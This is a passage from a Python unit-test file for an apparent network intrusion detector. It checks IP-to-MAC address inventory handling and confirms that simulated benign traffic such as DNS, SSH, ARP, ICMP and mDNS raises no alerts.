        self.assertTrue(inv.learn(ATTACKER, ATT_MAC, 0))
        self.assertFalse(inv.learn(ATTACKER, IOT_MAC, 10))                    # contested
        self.assertTrue(inv.learn(ATTACKER, IOT_MAC, 20, confirmed=True))     # new DHCP lease
        self.assertTrue(inv.learn(ATTACKER, ATT_MAC, 1000))                   # previous owner went silent
        inv.learn(GW, GW_MAC, 1000)
        inv.learn("192.168.30.2", GW_MAC, 1001)
        self.assertEqual(["192.168.30.2", GW], inv.ips_of(GW_MAC))
        self.assertEqual("0.0.0.0", inv.attacker_ip(GW_MAC))                  # a gateway is never named
        self.assertEqual("0.0.0.0", inv.attacker_ip("02:00:00:00:00:99"))

    # ---------------- No false positives on normal traffic ----------------
    def test_benign_traffic_is_quiet(self):
        rnd = random.Random(4)
        pkts = background(300)
        pkts += [eth(IOT_MAC) / IP(src=IOT_DEV, dst=GW) / UDP(sport=5000 + i, dport=53) /
                 DNS(rd=1, qd=DNSQR(qname=name)) for i, name in
                 enumerate(["pool.ntp.org", "api.vendor-cloud.com", "time.google.com", "mqtt.vendor-cloud.com"] * 5)]
        pkts += [eth(IOT_MAC) / IP(src=IOT_DEV, dst=EXTERNAL) / TCP(sport=46000 + i, dport=443, flags="S")
                 for i in range(3)]
        pkts += [eth("00:00:0c:00:00:10") / IP(src="192.168.10.5", dst=IOT_DEV) / TCP(sport=47000 + i, dport=22, flags="S")
                 for i in range(5)]                      # admin from MGMT logs in a few times
        pkts += [eth(IOT_MAC, "ff:ff:ff:ff:ff:ff") / ARP(op=1, psrc=IOT_DEV, hwsrc=IOT_MAC, pdst=GW) for _ in range(5)]
        pkts += [eth(IOT_MAC) / IP(src=IOT_DEV, dst=GW) / ICMP() / Raw(b"abcdefghijklmnopqrstuvwabcdefghi") for _ in range(10)]
        # Linux host: TTL 64 for unicast, but mDNS (RFC 6762) and other multicast use TTL 255
        pkts += [eth(IOT_MAC) / IP(src=IOT_DEV, dst="224.0.0.251", ttl=255) / UDP(sport=5353, dport=5353) /
                 DNS(qd=DNSQR(qname="_services._dns-sd._udp.local")) for _ in range(5)]
        pkts += [eth(IOT_MAC) / IP(src=IOT_DEV, dst="192.168.30.255", ttl=255) / UDP(sport=40000, dport=9999)
                 for _ in range(5)]
        rnd.shuffle(pkts)
        alerts = run(stamp(pkts, step=0.05))
        self.assertEqual([], [(a["type"], a["src_ip"]) for a in alerts])


if __name__ == "__main__":
    unittest.main()
